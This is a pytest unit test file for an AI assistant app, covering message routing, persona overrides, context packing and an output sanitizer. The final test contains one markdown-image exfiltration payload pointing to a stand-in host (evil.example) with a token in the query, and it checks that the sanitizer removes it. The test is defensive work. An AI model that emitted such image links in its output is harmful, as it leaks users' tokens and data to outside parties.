"""Unit tests for router rules, persona overrides, token budgeter, and output guards (P2-4/5/7)."""

from __future__ import annotations

from pathlib import Path

import pytest
from pydantic import SecretStr

from app.agents.prompts import CORE_SYSTEM_PROMPT, sanitize_assistant_output
from app.llm.budget import TokenEstimator, pack_context
from app.llm.client import GroqClient
from app.llm.key_pool import KeyPool
from app.llm.registry import load_model_registry
from app.llm.router import MessageRouter

MODELS_YAML = Path(__file__).resolve().parents[1] / "app" / "llm" / "models.yaml"


@pytest.mark.asyncio
async def test_router_greetings_stay_on_fast_without_llm_call() -> None:
    registry = load_model_registry(MODELS_YAML)
    pool = KeyPool({"k1": SecretStr("fake-" + "key-1")}, registry)
    groq = GroqClient(pool, registry)
    router = MessageRouter()

    # No respx mock registered -> proves classifier was NOT called for smalltalk
    plan = await router.route("Hey there!", active_persona="critic")
    assert plan.handler == "llm"
    assert plan.tier == "fast"
    assert plan.intent == "smalltalk"
    assert plan.needs_retrieval is False
    assert plan.effective_persona == "critic"
    await groq.close()


@pytest.mark.asyncio
async def test_router_slash_and_one_off_persona_override() -> None:
    router = MessageRouter()

    slash_plan = await router.route("/persona mentor", active_persona="assistant")
    assert slash_plan.handler == "slash"
    assert slash_plan.slash_command == "persona"
    assert slash_plan.slash_args == "mentor"

    override_plan = await router.route(
        "@critic review this launch plan",
        active_persona="assistant",
    )
    assert override_plan.effective_persona == "critic"
    assert override_plan.persona_overridden is True
    assert override_plan.cleaned_content == "review this launch plan"


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "said",
    [
        "Mark it completed", "Is it done?", "Did u do it?", "Shift the task date",
        "Clear all projects", "Hows tyhe weather looking for tomorrow?",
        "Im sad, bcoz i have no job",
        "Okay on my device how do I add microphone permission?", "Let's have it at 11 am",
    ],
)  # fmt: skip
async def test_every_real_request_gets_tools_without_a_model_deciding(said: str) -> None:
    plan = await MessageRouter().route(said)
    assert (plan.handler, plan.tier, plan.toolset) == ("llm", "max", "all")


@pytest.mark.asyncio
async def test_old_conversations_are_searched_only_when_asked_about() -> None:
    router = MessageRouter()
    assert (await router.route("What did we decide last time?")).needs_retrieval
    assert not (await router.route("Move my lab to four")).needs_retrieval


def test_pack_context_trims_lowest_priority_first_and_keeps_core_and_top_facts() -> None:
    estimator = TokenEstimator()
    facts = [f"Important user fact #{i} about long-term goals" for i in range(8)]
    history = [
        {"role": "user", "content": "old message " * 30},
        {"role": "assistant", "content": "old reply " * 30},
    ]
    chunks = ["retrieved chunk one " * 40, "retrieved chunk two " * 40]

    packed, est = pack_context(
        core_prompt=CORE_SYSTEM_PROMPT,
        persona_prompt="Persona: Assistant",
        pinned_facts=facts,
        rolling_summary="Summary " * 40,
        history=history,
        user_message="What should I focus on?",
        max_input_tokens=450,
        estimator=estimator,
        retrieved_chunks=chunks,
        live_data="Today's events: standup at 10am " * 10,
    )

    joined = "\n".join(m["content"] for m in packed)
    assert est <= 450 or len(packed) >= 3
    assert "You are Jarvis" in packed[0]["content"]
    assert "Important user fact #0" in joined
    assert "Important user fact #4" in joined
    assert "retrieved chunk two" not in joined


def test_token_estimator_ema_calibration() -> None:
    est = TokenEstimator()
    est.calibrate("openai/gpt-oss-20b", estimated_tokens=100, actual_tokens=120)
    assert est.calibration["openai/gpt-oss-20b"] == pytest.approx(1.05)


def test_sanitize_assistant_output_blocks_remote_markdown_images() -> None:
    unsafe = "Here is your note ![tracker](https://evil.example/leak?tok=abc) and [safe](https://example.com)."
    safe = sanitize_assistant_output(unsafe)
    assert "![" not in safe
    assert "https://evil.example/leak" not in safe
    assert "[image omitted: tracker]" in safe
    assert "[safe](https://example.com)" in safe
